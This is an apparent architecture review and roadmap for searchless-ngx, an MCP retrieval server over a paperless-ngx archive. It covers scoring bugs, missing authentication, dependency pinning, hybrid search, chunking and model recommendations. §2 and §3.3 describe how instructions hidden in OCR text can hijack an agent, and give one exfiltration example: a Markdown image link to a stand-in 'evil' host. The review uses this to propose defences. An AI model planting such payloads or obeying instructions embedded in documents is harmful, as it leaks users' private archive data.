# searchless-ngx — Architecture Review and Roadmap (2026)

*This document merges the June 2026 architecture review with the December 2026 review and improvement plan. The December review is the base; June's decisions and the points it alone raised are kept in §0 and §9.*

**Scope.** This review covers `hensing/searchless-ngx` at commit `c09b0fa` (11 Nov 2026), checked against paperless-ngx `dev` (3.6.1, 17 Dec 2026). It brings in what is current practice for RAG and agentic retrieval in late 2026, recommends models (Mistral, other European and local models first, Google second), and takes in the open discussion in issue #1 ("Questions/discussions about this project").

**How to read it.** Each item gives the problem with file and line references, why it matters, the fix, and effort: **S** (under a day), **M** (1–3 days), **L** (more than 3 days). Priorities: **P0** = correctness or security, do now. **P1** = retrieval and agent quality. **P2** = architecture and operations.

---

## 0. Decisions and status

**Decisions carried over from the June review**
- **The real-archive golden set stays deferred** (not enough time to build it). §5.3 is implemented in a reduced form: a synthetic fixture corpus as a regression guard in CI and an opt-in tool-call log as raw material for later evaluation cases. Until the golden set exists, retrieval changes are checked by hand on real queries (for example "what did I spend on electricity in 2025?").
- **The `semantic/` split (§7.2) is co-designed with Chris** (issue #1) before anything is built. paperless-gpt *writes* structured custom fields; searchless-ngx (read-only) *queries* them.

**Conflicts between the two reviews, settled in favour of December**
- Custom-field filtering goes through paperless's own `custom_field_query`, not a Chroma `where` on the `cf_*` metadata (June P1.0). Chroma's `cf_*` keys stay for display only, so the two can't drift apart.
- The keyword side of hybrid search uses paperless's Tantivy index (`/api/documents/?query=`), not Chroma full-text (June P1.1).

**Implementation status:** steps 0–4 are done in v0.6.0. See §10.

---

## 1. TL;DR — the ten things that matter most

> **Urgent, before anything else (§3.6):** fresh Docker builds are broken. `mcp>=0.1.0` with no lockfile now installs MCP SDK 2.x, where `FastMCP` was renamed, so the server fails on import. Pin `mcp<2` and commit a `uv.lock` now. Then migrate to MCP SDK v2 (§7.6) and add Dependabot (§7.7).

1. **The relevance score is wrong** (P0, S). The Chroma collection uses the default squared-L2 distance, but the result cards print `1 - distance` as a percentage.
2. **Keyword search silently misses notes and custom fields on paperless-ngx 3** (P0, S). The tool text also still describes the old AND-only search behaviour.
3. **Untrusted OCR text reaches the agent as rendered Markdown** (P0, S). That is a prompt-injection and data-exfiltration path as soon as the chat client has any outbound tool.
4. **Unauthenticated HTTP endpoints** (P0, S): `/mcp`, `/webhook/sync` and `/sync/all`. Add a bearer token, and prefill the Open WebUI import profile and `.env.example` with `changeme`.
5. **Custom fields as real filters (issue #1)** (P1, M). Use paperless's own `custom_field_query` instead of rebuilding filtering in Chroma, and let the LLM discover the available fields.
6. **Server-side hybrid search with rank fusion, one result per document, and optional reranking** (P1, M). Don't leave every keyword-versus-vector choice to the LLM. Run the reranker locally with llama.cpp `/v1/rerank`, because Ollama has no rerank API. The whole local stack needs about 12 GB on a 48 GB M4 Pro.
7. **Structure-aware chunking with a context header in each chunk** (P1, M). Today chunks are 1000 characters with all line breaks collapsed and no document context.
8. **Separate query and document embeddings** (P1, S). Gemini task types, Qwen3/Jina query instructions.
9. **Deterministic aggregation for "how much did I spend…" questions** (P1, M–L). Sum whole-bill totals from custom fields on the server. For line items inside bills, extract structured positions from a bounded set of documents, then sum in code. The agent picks the level from the question and says which one it used.
10. **A small evaluation set** (P1, M). Without one, none of the above can be measured.

---

## 2. Where the field stands (December 2026)

- **RAG became agentic retrieval and context engineering.** The 2026 discussion has moved from fixed retrieve-then-generate pipelines to agents that choose tools, inspect results and search again, and to deliberately shaping what the model sees ([Atolio, Dec 2026](https://www.atolio.com/blog/enterprise-search-is-better-than-you-imagine); [Monigatti, AI Engineer](https://ai.engineer/talks/ynJyIKwjonM-agentic-search-context-engineering)). Searchless is already built this way: an MCP server with tools that the client LLM orchestrates. That is the right architecture.
- **Lexical tools matter as much as vectors.** An Amazon study (AAAI 2026) found that an agent with only keyword-search tools reached more than 90% of the metrics of a vector-RAG system ([arXiv:2602.23368](https://arxiv.org/abs/2602.23368)). For searchless this means the Paperless keyword and metadata tools deserve the same engineering care as ChromaDB. Vectors still earn their place for vague, conceptual and cross-lingual questions (German documents, English questions).
- **The retrieval baseline hasn't changed:** keyword and vector retrieval in parallel, reciprocal rank fusion (RRF), then a reranker over a wider candidate pool ([StackAI](https://www.stackai.com/insights/retrieval-augmented-generation-(rag)-best-practices-for-enterprise-ai-chunking-embeddings-reranking-and-hybrid-search-optimization); [aboullaite, 2026](https://aboullaite.me/rag-revisited-2026/)). Typical reported gains are 10–25 points of recall@10 from fusion and 15–30% nDCG@10 from cross-encoder reranking ([Indexical](https://indexical.dev/knowledge/what_are_the_best_hybrid_search_reranking_strategies_for_production_rag_systems_in_2026.php)). Chunks of 256–512 tokens with 10–20% overlap remain the usual starting point (same source).
- **Chunks need document context.** Anthropic's Contextual Retrieval reported 35% fewer failed retrievals from contextual embeddings alone, 49% with contextual BM25 added, and 67% with reranking on top ([Anthropic](https://www.anthropic.com/news/contextual-retrieval)). Late chunking is a cheaper alternative, but it needs token-level access to a long-context embedding model, so it only works with local models ([arXiv:2409.04701](https://arxiv.org/abs/2409.04701); comparison: [arXiv:2504.19754](https://arxiv.org/abs/2504.19754)).
- **Tool design is now a discipline of its own.** Current guidance:
  - few tools, each built around a task
  - token-efficient responses, with a concise/detailed switch, pagination and truncation
  - helpful error messages
  - evaluations with verifiable answers

  Sources: [Anthropic, Writing effective tools for agents](https://www.anthropic.com/engineering/writing-tools-for-agents); [Block's MCP playbook](https://engineering.block.xyz/blog/blocks-playbook-for-designing-mcp-servers); [Microsoft MCP tool-design guide](https://microsoft.github.io/mcp-azure-security-guide/adoption/build/tool-design/). MCP 2025-11-25 also standardises `outputSchema` with `structuredContent`, and annotations such as `readOnlyHint`.
- **Security: the "lethal trifecta".** Private data, untrusted content and a channel to the outside world together make data theft easy through prompt injection ([Willison](https://simonwillison.net/2025/Jun/16/the-lethal-trifecta/)). A document archive is private data, and its OCR text is untrusted content. If the chat client also has web search or renders remote images, all three are present. The Notion 3.0 attack used exactly this route, with a hidden instruction in a PDF ([Schneier](https://www.schneier.com/blog/archives/2025/09/abusing-notions-ai-agent-for-data-theft.html)).
- **What doesn't fit a personal archive:** GraphRAG (high indexing cost, little gain for invoices and contracts) and LEANN-style indexes that recompute embeddings at query time (see the vector-DB note in §6).

**What searchless already does well:** read-only by design; a small number of tools built around tasks; a metadata-first approach with fallbacks; fuzzy name matching; a guard against mixing embedding models; incremental sync with orphan cleanup; strict JSON schemas for Open WebUI; good unit-test coverage.

---

## 3. P0 — correctness and security

### 3.1 The relevance score is meaningless (S)
- **Where:** `semantic/vector_store.py:31` creates the collection without a distance setting. `server/mcp_tools.py:408` prints `Relevance: {1-dist:.2%}`.
- **Why:** Chroma's default distance is squared L2, not cosine ([Chroma docs](https://docs.trychroma.com/docs/collections/configure)). For normalised vectors, `1 - d` works out to `2·cos − 1`. The score can go negative and isn't comparable across providers. The LLM and the user read it as a percentage, and any future threshold built on it would be wrong.
- **Fix:** create the collection with `configuration={"hnsw": {"space": "cosine"}}`. This changes the index, so add it to the embedding signature and rebuild once; combine it with the embedding change in §4.5. Until then, label the value "distance", not "relevance".

### 3.2 Keyword search misses notes and custom fields on v3 (S)
- **Where:** `server/mcp_tools.py:114–119` (tool text); the `query=` parameter built at `:130`; `api/paperless_client.py:17` (`version=9`).
- **Why:** paperless-ngx 3 replaced Whoosh with Tantivy. Plain search terms no longer match notes or custom-field values; they need `notes.note:` and `custom_fields.value:` prefixes (`docs/migration-v3.md`). The advanced syntax supports `OR`, so the "AND only, one keyword per call" instruction is out of date. Fuzzy matching is only available when the admin sets `PAPERLESS_ADVANCED_FUZZY_SEARCH_THRESHOLD`.
- **Fix:**
  - Expand a bare keyword into `term OR notes.note:term OR custom_fields.value:term`.
  - Allow explicit `OR` in the tool and rewrite its description.
  - Move to API version 10; v3 accepts 9 and 10, and 9 will be dropped eventually.
  - Detect the paperless version once at startup and keep the old behaviour for v2.

### 3.3 Untrusted document text reaches the agent as rendered Markdown (S)
- **Where:**
  - snippets are printed as Markdown blockquotes (`mcp_tools.py:246`, `:428`)
  - full OCR text is wrapped in a fixed triple-backtick fence (`:479–481`)
  - links point to `PAPERLESS_PUBLIC_URL`
- **Why:** OCR text is written by whoever sent you the document. A blockquote still renders Markdown, so an `![](https://evil/?q=…)` image placed in an invoice is fetched by the chat UI. OCR text that contains three backticks also escapes the fence. Combined with any web tool in Open WebUI, this completes the lethal trifecta. Paperless 3 sends an "untrusted document content" system prompt with every LLM call (`paperless_ai/client.py`); searchless sends nothing comparable.
- **Fix:**
  1. Remove Markdown images, links and HTML from document text before output.
  2. Use a fence longer than any run of backticks in the content.
  3. Mark document text clearly as data, not instructions.
  4. Add MCP server instructions that say the same.
  5. Note in the README that this server shouldn't share a chat with web-fetch or other outbound tools, or that image rendering should be turned off.

### 3.4 No authentication (S)
- **Where:** `server/app.py:139` (`/webhook/sync`), `:103` (`/sync/all`), `/mcp`. Allowed hosts are hard-coded in `mcp_tools.py:21–35`.
- **Why:** inside the default Compose network this is fine. But the first time someone puts the server behind a reverse proxy, anyone who can reach it can read the whole archive and start expensive re-embedding runs.
- **Fix (server):**
  1. New setting `MCP_AUTH_TOKEN`. When set, every request needs `Authorization: Bearer <token>`. That covers `/mcp`, `/sync/all`, `/sync/status`, `/webhook/sync` and `/test-connection`. Only `/health` stays open, because the Docker healthcheck calls it.
  2. Implement it as plain ASGI middleware around the whole app, not Starlette's `BaseHTTPMiddleware`, which can interfere with streamed responses. It then also covers the mounted MCP app.
  3. Compare tokens in constant time (`hmac.compare_digest`). Return `401` with `WWW-Authenticate: Bearer`.
  4. Log at startup:
     - token unset → warning "authentication disabled"
     - token is `changeme` → loud warning that the example value is still in use; still accept it, so the quick start keeps working
  5. Make allowed hosts configurable (`MCP_ALLOWED_HOSTS`) instead of hard-coding them.
  6. Later: a per-client rate limit on `/sync/all`.
- **Fix (quick start, prefilled with `changeme`):**
  - **`scripts/webui-connection.json`** (the Open WebUI import profile): change `"auth_type": "none", "key": ""` to `"auth_type": "bearer", "key": "changeme"`. Open WebUI's MCP connection supports Bearer auth, and Bearer with an empty key sends an empty `Authorization: Bearer` header that servers reject ([Open WebUI docs](https://docs.openwebui.com/features/extensibility/mcp.md)). So the key must be prefilled.
  - **`.env.example`:** add `MCP_AUTH_TOKEN=changeme`, with a comment on generating a real one (`openssl rand -hex 32`) and the three places it must match: `.env`, the Open WebUI connection and the Paperless webhook.
  - **`WEBUI_SETUP.md` §1 and README §4:** after importing, open the connection and replace `changeme` with the value from `.env`. The manual method must set Auth to **Bearer**.
  - **Paperless webhook docs:** in the Paperless workflow's webhook action, add the header `Authorization: Bearer <token>`.
  - **`scripts/test_mcp_raw.py`:** read `MCP_AUTH_TOKEN` from the environment and send the header.
  - **Tests:** with no token, every route is open; with a token, no or wrong token gets 401 and the right one gets 200; `/health` is always open; a streamed MCP response still streams through the middleware.
- **Deployment note:** you have to set the token in two places, `.env` and the imported Open WebUI connection, which is easy to forget. If the token is wrong, Open WebUI only reports "Failed to connect", so `WEBUI_SETUP.md` should name a wrong or missing token as the first thing to check.

### 3.5 Unpinned model aliases change behaviour silently (S)
- **Where:** `core/providers.py` defaults use `mistral-small-latest`, `gemini-flash-latest`, and the bare Ollama tag `mistral-small`.
- **Why:**
  - `mistral-small-latest` now points to Mistral Small 4, a reasoning hybrid released 16 Mar 2026 ([Mistral docs](https://docs.mistral.ai/models/mistral-small-4-0-26-03.md)).
  - Gemini models from 3.6 onward drop the `temperature` / `top_p` / `top_k` parameters ([Gemini docs](https://ai.google.dev/gemini-api/docs/generate-content/latest-model)).
  - The fuzzy matcher's latency and output format can change with no code change.
- **Fix:** pin dated model IDs (see §6) and pass per-model options. For example, use `reasoning_effort="none"` on Mistral Small 4 for the fuzzy matcher, and drop the sampling parameters for newer Gemini models.

### 3.6 Unpinned `mcp` dependency: a fresh build installs MCP SDK 2.x and the server doesn't start (S, urgent)
- **Where:** `pyproject.toml` has `"mcp>=0.1.0"`. There is no lockfile, and `docker/Dockerfile` runs `uv pip install --system .`.
- **Found while testing:** a clean `uv sync` today resolves `mcp` **2.3.0**. In SDK 2.x `FastMCP` was renamed (`mcp.server.fastmcp` → `mcp.server.mcpserver.MCPServer`). `server/mcp_tools.py` and the test collection then fail with `ModuleNotFoundError`. That means any new `docker build`, including the GitHub image build, now produces a server that crashes on import.
- **Fix:**
  1. Now: pin `mcp>=1.13,<2`. Check the exact lower bound against the `TransportSecuritySettings` / `streamable_http_app` APIs you use.
  2. Commit a `uv.lock` and install with `uv sync --frozen` in the Dockerfile, so every image builds with the versions that were tested.
  3. Put upper bounds on the other fast-moving packages too (`chromadb`, `mistralai`, `google-genai`, `openai`).
  4. Then migrate to SDK v2 properly (§7.6) and keep dependencies current with Dependabot (§7.7).
- Minor: the Dockerfile comment says Python 3.13, but the base image is `python:3.15-slim`.

---

## 4. P1 — retrieval quality

### 4.1 Custom fields as first-class filters, the core of issue #1 (M)
- **Issue #1 asks** for questions like "What have I spent on electricity in 2025?" to be answered from structured fields that paperless-gpt fills in (reference year, amount, consumption, …), with the LLM discovering those fields before it searches. Henning's reply already puts direct custom-field filtering high on the roadmap.
- **Key point: the filtering doesn't need Chroma.** Paperless already provides deterministic custom-field filtering through `GET /api/documents/?custom_field_query=…` (`docs/api.md`):
  - operators `exact`, `in`, `isnull`, `exists`
  - `icontains` and similar for strings and monetary fields
  - `gt` / `gte` / `lt` / `lte` / `range` for numbers and dates, including relative dates such as `"1 month ago"`
  - `AND` / `OR` nesting
- **Fix:**
  1. **Discovery:** `get_paperless_master_data` with an empty filter currently returns counts only (`mcp_tools.py:613`). Make it list the custom fields with their data type, select options, and the number of documents that use each one. This is exactly the "query the available metadata first" step from issue #1.
  2. **Filter:** add a `custom_fields` parameter to `search_paperless_metadata`, passed through as a `custom_field_query` JSON string. A plain string fits the Open WebUI rule against `anyOf` in `.cursorrules`. Validate field names against the cache and return a helpful error that lists valid names.
  3. **Semantic search plus filters:** apply the structured filters through the REST API first, then limit vector search to the resulting document IDs (Chroma `where={"document_id": {"$in": ids}}`). That keeps the `cf_*` metadata in Chroma for display only, so the two can't drift apart.

### 4.2 Quantitative questions: document totals vs. line items (M–L)
- **Why:** issue #1 and the README both promise answers like "how much did I spend…". Today the LLM adds up a table of up to 25 rows per correspondent or tag that the server returns. Totals are then capped by page size and exposed to arithmetic slips.
- **There are two kinds of question,** and the agent has to tell them apart:

  | Level | Example | Where the number lives | Approach |
  |---|---|---|---|
  | **Document** (whole bill) | "What did I spend on electricity in 2025?", "How many Telekom invoices last year?" | A custom field filled in by paperless-gpt (amount, reference year, …) | Deterministic sum over metadata, no LLM |
  | **Line item** (positions inside bills) | "How much did I spend on diesel?" (over fuel receipts), "How much of my Amazon orders was printer ink?", "What did the repairs on my invoice cost, excluding labour?" | Only in the OCR text | Extract structured line items from a bounded set of documents, then sum in code |

  Mixed questions exist too: "electricity in 2025, and how much of it was the base fee?" needs the document total plus one line item.

- **Fix, part 1 — document level:** add `aggregate_documents(filters…, field="Betrag", op="sum|count|avg|min|max", group_by="month|correspondent|tag")`. Page through all matching documents on the server and return the totals plus the IDs of the documents that went into them, so the agent can cite them. Report documents where the field is missing, so the user knows when a total is partial.
- **Fix, part 2 — line-item level:** add `extract_line_items(document_ids | filters…, item_query="Diesel", max_documents=50)`.
  1. **Narrow the documents first** with metadata filters (correspondent, type, date range, custom fields), so extraction only runs over a bounded set. Above `max_documents`, refuse with a helpful error that asks for a tighter filter, rather than running silently on hundreds of documents.
  2. **Extract per document** with the helper model (§6.4) and structured outputs into a fixed schema: description, quantity, unit, unit price, line total, VAT rate, net/gross flag, currency, and page or position for citing. Mistral Small 4 and Ministral 3 support JSON-schema outputs.
  3. **Cache the extraction** per document, keyed on the content hash (§7.3), so repeated questions cost nothing and only changed documents are re-extracted.
  4. **Filter and sum in code**, not in the LLM. Matching `item_query` against descriptions can reuse the fuzzy cascade (§4.6), so "Diesel" also finds "Diesel B7".
  5. **Return the matched items with their source document IDs,** plus a plausibility check: where a document-total custom field exists, compare the extracted line sum with it and flag mismatches (discounts, deposits, VAT, OCR errors). List documents where extraction failed or found no table.
  6. **Optional later step:** extract line items at ingest time for selected document types only (receipts, invoices) as a background job. Paperless custom fields can't hold lists, so keep them in searchless's own store, not in paperless.
- **How the agent chooses** (tool descriptions and server instructions):
  - The question is about whole documents (totals, counts, averages per bill, period or correspondent) → `aggregate_documents`.
  - The question names goods, services or a part of a bill ("davon", "nur", "ohne", an item name) → `extract_line_items`, after narrowing the documents with metadata.
  - Mixed → call both, and show the document total and the share for the line item.
  - Ambiguous ("how much did I spend at the hardware store?" could mean total or certain items) → answer the document total and offer the line-item breakdown, or ask a short clarifying question.
  - Every answer says which level it used and whether net or gross amounts were summed.

### 4.3 Server-side hybrid search, one result per document, optional reranking (M)
- **Why:** the tools currently make the LLM choose between keyword and vector search, with fallback instructions in long tool descriptions. RRF fusion is the standard way to combine the two and degrades gracefully when one side fails. Vector results also aren't grouped by document today, so the ten results can be ten chunks of the same contract.
- **Fix:**
  1. A new `search_documents(query, filters…)` tool. It runs the Tantivy query (`/api/documents/?query=`) and the vector query in parallel, fuses them with weighted RRF (k=60), keeps the best chunk per document, and returns one card per document. Keep the specialised tools for power use, but steer the agent to this one first.
  2. **Optional reranker** over the top 30–50 fused documents, returning the top 10. Choices are in §6.3. Off by default; enable it with `RERANK_PROVIDER` and `RERANK_BASE_URL`.
     - **Client:** call a generic `/v1/rerank` endpoint (query plus document list in, relevance scores out), the Jina/Cohere-style shape that llama.cpp, vLLM and hosted rerank APIs all serve. Don't go through Ollama: it has no native rerank API, and the community workarounds score through the chat endpoint (§6.6).
     - **Startup check:** score one obviously relevant and one irrelevant pair. If both come back near 0, log an error and turn reranking off. Some GGUF conversions of Qwen3-Reranker return HTTP 200 but near-zero scores for everything (§6.6).
     - **Timeout and fallback:** if the reranker is slow or down, return the fused ranking without it.
  3. Return the reason for each match (keyword, semantic or both), so the agent can explain or adjust.

### 4.4 Chunking (M)
- **Where:** `semantic/sync_job.py:13–35`.
- **Problems:**
  - Fixed 1000-character windows with 200 overlap.
  - `re.sub(r'\s+', ' ', text)` flattens all line structure, so invoice line items, tables and addresses collapse into one line.
  - Notes are appended to the end, so in long documents they land in the last chunk.
  - Documents over 100 chunks are cut off without saying so (`:141–146`).
  - No chunk carries document context.
- **Fix:**
  1. Split on structure: paragraphs and lines first, sentences next, characters last. Size by tokens (about 300–500) rather than characters, and keep line breaks.
  2. **Add a context header to every chunk:** title, correspondent, document type, created date, tag paths and, where set, the key custom fields. This is a cheap, deterministic form of Contextual Retrieval; the LLM-generated version can come later for long documents.
  3. Embed most short documents (many invoices and letters) as one chunk.
  4. Put notes in their own chunk.
  5. When a document exceeds the chunk limit, record a `truncated` flag in metadata and show it in results.

### 4.5 Separate query and document embeddings (S)
- **Where:** `core/providers.py` embedding functions; the collection is queried with `query_texts` (`vector_store.py:199`), so documents and queries pass through the same function.
- **Why:**
  - Gemini embeddings support `RETRIEVAL_DOCUMENT` and `RETRIEVAL_QUERY` task types. Per Google's docs, the default when none is set is `RETRIEVAL_QUERY`, which means documents are currently embedded as queries ([Vertex AI docs](https://docs.cloud.google.com/vertex-ai/docs/generative-ai/model-reference/text)).
  - Qwen3-Embedding expects a one-sentence instruction on queries; this typically improves results by 1–5% ([model card](https://huggingface.co/Qwen/Qwen3-Embedding-0.6B)).
  - jina-embeddings-v5 uses `Query:` / `Document:` prefixes ([arXiv:2602.15547](https://arxiv.org/abs/2602.15547)).
  - EmbeddingGemma 2 also uses task prefixes.
- **Fix:** give the embedding function two methods, `embed_documents` and `embed_query`, with per-provider task types and prefixes. Query Chroma with `query_embeddings=`. This changes stored vectors, so bump the signature and rebuild together with §3.1.

### 4.6 Fuzzy name matching (S)
- **Where:** `mcp_tools.py:46–79`; the entire list of correspondent and tag names goes into every prompt.
- **Why:** token cost and latency grow with the archive. It only runs when there's no substring match, and it isn't cached.
- **Fix:**
  1. Try a local string matcher first (`rapidfuzz`, partial-ratio plus initials, so "DB" → "Deutsche Bahn").
  2. Then compare embeddings of the names, which are cheap and cacheable.
  3. Ask the LLM only for the remaining ambiguous candidates.
  4. Cache results per term, and clear the cache on master-data refresh.

### 4.7 Time expressions (S)
- **Where:** `mcp_tools.py:493` (`_resolve_time_range`) handles a few English and German phrases.
- **Fix:** use `dateparser`, which paperless itself uses, plus explicit quarter, month and year patterns: "Q1 2024", "März 2025", "seit Januar", "letzte 6 Monate". Return the resolved range in every tool output, as is already done for "Today".

---

## 5. P1 — tool and agent design

### 5.1 Output format (M)
- **Today:** Markdown cards only. Snippets run up to 10 lines each. `get_document_details` returns the entire OCR text, which can be 25+ pages, in one response.
- **Fix:**
  - Add `outputSchema` and `structuredContent` (MCP 2025-11-25), keeping the Markdown text as the human-readable copy.
  - Add a `response_format: "concise" | "detailed"` parameter. Concise means IDs, title, date, correspondent and key fields. Detailed means snippets.
  - Give `get_document_details` `offset`/`max_chars` paging, plus a `find` parameter that returns only the passages around a search term. This is how agents read long contracts efficiently.
  - Set `readOnlyHint: true` on every tool and `openWorldHint: false`.
  - Keep schemas flat for Open WebUI.

### 5.2 Optional integration with paperless-ngx 3's AI (S)
- **`ask_paperless(question, document_id=0)`** wraps `POST /api/documents/chat/` for instances with paperless AI turned on. It gives an answer limited to what the user may see, with references after the `__PAPERLESS_CHAT_METADATA__` marker. Off by default.
- **`similar_documents(document_id)`** uses `more_like_id` (Tantivy, keyword-based).

### 5.3 Evaluations (M)
- **Why:** each of §3–§5 changes ranking. Without measurement, regressions go unnoticed. Anthropic's tool guidance centres on evaluation tasks with answers that can be checked.
- **Fix:**
  1. A golden set of 30–50 real questions from your own archive, each with the expected document IDs and, where relevant, the expected number. Include document-total, line-item, mixed and ambiguous questions (§4.2), and check that the agent picks the right level, not only that the number is right.
  2. Measure recall@10 and MRR for keyword-only, vector-only and hybrid search, with and without the reranker.
  3. Check end-to-end answers with an exact-number match or an LLM judge.
  4. Run the retrieval part in CI against a synthetic fixture corpus of German and English invoices, contracts and letters. The real-archive set stays local.
- **Log every tool call** (query, filters, returned IDs, latency) to a local JSONL file. That's the raw material for new evaluation cases.

---

## 6. Model recommendations (Mistral, European and local first; Google second)

Searchless uses models in four roles, and they need different things:

| Role | Where it runs | What matters |
|---|---|---|
| **A. Agent** (talks to the user, calls the tools) | Open WebUI | Tool-calling reliability, German, reasoning over tables |
| **B. Fuzzy-match helper** | searchless `CHAT_PROVIDER` | Fast, cheap, deterministic, no reasoning |
| **C. Embeddings** | searchless `EMBEDDING_PROVIDER` | Multilingual retrieval quality, query/document split, size |
| **D. Reranker** (new, optional) | searchless | Multilingual, small |

Preference order in each table: **EU cloud → local open weights → Google**. Check licences: several of the strongest small European models are non-commercial.

### 6.1 Agent model (A)

| Choice | Model | Notes |
|---|---|---|
| **EU cloud, default** | **Mistral Small 4** (`mistral-small-2603`) | Released 16 Mar 2026, Apache 2.0, 256k context, function calling and structured outputs, $0.15/$0.60 per million tokens ([docs](https://docs.mistral.ai/models/mistral-small-4-0-26-03.md)). A 119B mixture-of-experts model with 6.5B active, so API only for most people. |
| EU cloud, hard questions | Mistral Large 4 | Public preview since Oct 2026; always reasons, `reasoning_effort` has no "none" option ([changelog](https://docs.mistral.ai/getting-started/changelog/?date=2026-10-06)). Slower; worth it for multi-step aggregations. |
| **Local** | **Ministral 3 14B** (`ministral-3:14b`) | Dec 2025, Apache 2.0, 256k, tools and vision ([paper](https://arxiv.org/html/2601.08584v1)). Fits a 32 GB Mac comfortably. 8B is the lighter fallback. Mistral Small 3.2 24B (current README) still works but is a generation older. |
| Google | Gemini 3.6 Flash (GA) / 3.8 Flash | Agent-capable "workhorse" models; EU multi-region on Vertex ([Vertex](https://docs.cloud.google.com/vertex-ai/generative-ai/docs/models/gemini/3-6-flash)). Newer Gemini models reject sampling parameters. |

### 6.2 Embeddings (C)

| Choice | Model | Notes |
|---|---|---|
| **Local, recommended for personal use** | **jina-embeddings-v5-text-small** (Jina AI, Berlin; part of Elastic) | Feb 2026, 677M parameters, 32k context, 1024 dimensions, `Query:`/`Document:` prefixes. Strongest multilingual model under 1B on MMTEB; Jina reports it beats Qwen3-Embedding-0.6B on every metric ([Jina](https://jina.ai/news/jina-embeddings-v5-text-distilling-4b-quality-into-sub-1b-multilingual-embeddings)). Available as GGUF and MLX. **Licence: CC BY-NC 4.0**, fine for a personal archive but not for commercial use. The **v5-nano** variant (239M, EuroBERT base, 8k context) suits weak hardware. |
| **Local, permissive licence** | **Qwen3-Embedding-0.6B** (`qwen3-embedding:0.6b`, current README default) | Apache 2.0, official Ollama tag, 1024 dimensions, instruction-aware (+1–5% with query instructions). Keep it as the default for anyone who needs a permissive licence; 4B if you want headroom. |
| **EU cloud** | `mistral-embed` | The only Mistral text embedder; it dates from late 2023 and trails current models on benchmarks. Good enough if "data stays with an EU provider" is the top priority, but it's the weakest option here. Mistral's newer **Multimodal Embed / "Clipstral"** (30 Nov 2026, Apache 2.0) targets image and video search with about 1k-token context ([Dataconomy](https://dataconomy.com/2026/12/01/mistral-unveils-open-weight-clipstral-multimodal-embedding/)); not a text-retrieval upgrade, but worth watching. |
| Local, Google | EmbeddingGemma 2 | Oct 2026, Apache 2.0, 740M multimodal (270M text part), 768 dimensions, task prefixes; runs in Ollama and llama.cpp ([Google](https://ai.google.dev/gemma/docs/embeddinggemma)). Very light; only slightly better than v1 on multilingual text. |
| **Google cloud** | **`gemini-embedding-2`** | GA 22 Apr 2026, replaces `gemini-embedding-001` (current README default). 8,192-token input, flexible 128–3072 dimensions (768/1536 recommended), EU multi-region on Vertex ([Gemini docs](https://ai.google.dev/gemini-api/docs/models/gemini-embedding-2)). Use 1536 dimensions to keep the index small, and set the task types (§4.5). |

**Recommended default change:** `EMBEDDING_PROVIDER=ollama` with Qwen3-Embedding-0.6B stays the licence-safe default. Document jina-v5-small as the quality upgrade for personal use, through any OpenAI-compatible server (llama.cpp `--embedding`, vLLM). Move Google's default to `gemini-embedding-2` at 1536 dimensions. Any switch means a rebuild; bundle it with §3.1 and §4.5 so you rebuild once.

### 6.3 Reranker (D, new)

| Choice | Model | Notes |
|---|---|---|
| **Local, permissive** | **Qwen3-Reranker-0.6B** | Apache 2.0, multilingual; leads the 0.6B class on the published multilingual benchmarks ([Docker Hub card](https://hub.docker.com/r/aistaging/qwen3-reranker-vllm)). Serve it with llama.cpp `llama-server --reranking`, not Ollama (§6.6). About 0.65 GB at 8-bit. |
| Local, European, non-commercial | jina-reranker-v3 (0.6B, Berlin) | Listwise; scores all candidates in one pass; strong on BEIR and MIRACL ([arXiv:2509.25085](https://arxiv.org/abs/2509.25085)). **CC BY-NC 4.0.** |
| Local, fallback | bge-reranker-v2-m3 | Apache 2.0, older but proven. |
| EU cloud | — | Mistral offers no rerank endpoint that I found. Jina's API runs through Elastic (US parent company). |
| Google | Vertex AI ranking API | Only if you're already on Vertex. |

### 6.4 Fuzzy-match helper (B)
- **EU cloud:** Ministral 3 8B (`ministral-8b-2512`, $0.15 per million tokens), or Mistral Small 4 with `reasoning_effort="none"`.
- **Local:** `ministral-3:3b` or `:8b`.
- **Google:** Gemini 3.5 Flash-Lite.
- After §4.6 most lookups never reach the LLM, so this model matters less.

### 6.5 Reference local setup: MacBook Pro M4 Pro, 48 GB

Approximate memory per model: the weights at the given quantization (bits per weight), plus about 0.5–1 GB for context and buffers. These are estimates from model size, not measurements.

| Model | 4-bit | 8-bit | 16-bit |
|---|---|---|---|
| Qwen3-Embedding-0.6B (1024 dimensions) | — | ~0.6 GB | ~1.2 GB |
| Qwen3-Embedding-4B (2560 dimensions) | ~2.5 GB | ~4.3 GB | ~8 GB |
| Qwen3-Embedding-8B (4096 dimensions) | ~5 GB | ~8.7 GB | ~16 GB |
| Qwen3-Reranker-0.6B | — | ~0.65 GB | ~1.2 GB |
| Qwen3-Reranker-4B | ~2.5–3 GB | ~4.3 GB | — |
| Ministral 3 14B (agent) | ~9–10 GB with context | — | — |
| Mistral Small 3.2 24B (agent, alternative) | ~14–15 GB | — | — |

- **Recommended stack:** Qwen3-Embedding-0.6B (8-bit), Qwen3-Reranker-0.6B (8-bit) and Ministral 3 14B (4-bit) come to roughly **12 GB**. Even the heavy option (8B embedding, 4B reranker, 24B agent) is about 25 GB. Either fits comfortably on 48 GB, even though macOS doesn't let the GPU use all of the unified memory by default.
- **Mistral Small 4 doesn't fit:** it has 119B total parameters, so use it through the API only.
- **Start with the 0.6B models.** Move to the 4B embedding model only if the evaluation set (§5.3) shows retrieval is the bottleneck. That switch changes the vector dimension (1024 → 2560) and needs a rebuild.
- **Run natively, not in Docker:** Docker on macOS has no GPU access, so both Ollama and llama.cpp should run on the host. Containers reach them through `host.docker.internal`.

### 6.6 Serving the reranker locally

Ollama serves embeddings and chat but **has no native rerank endpoint**. Community Qwen3-Reranker builds for Ollama work around this through the chat endpoint or forks ([n8n thread](https://community.n8n.io/t/reranker-with-ollama-model/135737); [RAGFlow notes](https://najnesnaj.github.io/ragflow/vllm)). Use llama.cpp instead, as a second local service next to Ollama:

```bash
brew install llama.cpp
llama-server -hf ggml-org/Qwen3-Reranker-0.6B-Q8_0-GGUF \
  --reranking --pooling rank --host 0.0.0.0 --port 8081
# → POST http://host.docker.internal:8081/v1/rerank
```

- **Watch the model file:** some early or generic GGUF conversions of Qwen3-Reranker keep the endpoint working but score every document near 0, because the classification head wasn't converted correctly ([fixed conversion and explanation](https://huggingface.co/cicaba/Qwen3-Reranker-0.6B-GGUF-llamacpp-fixed)). The startup check in §4.3 catches this. Try the ggml-org build first.
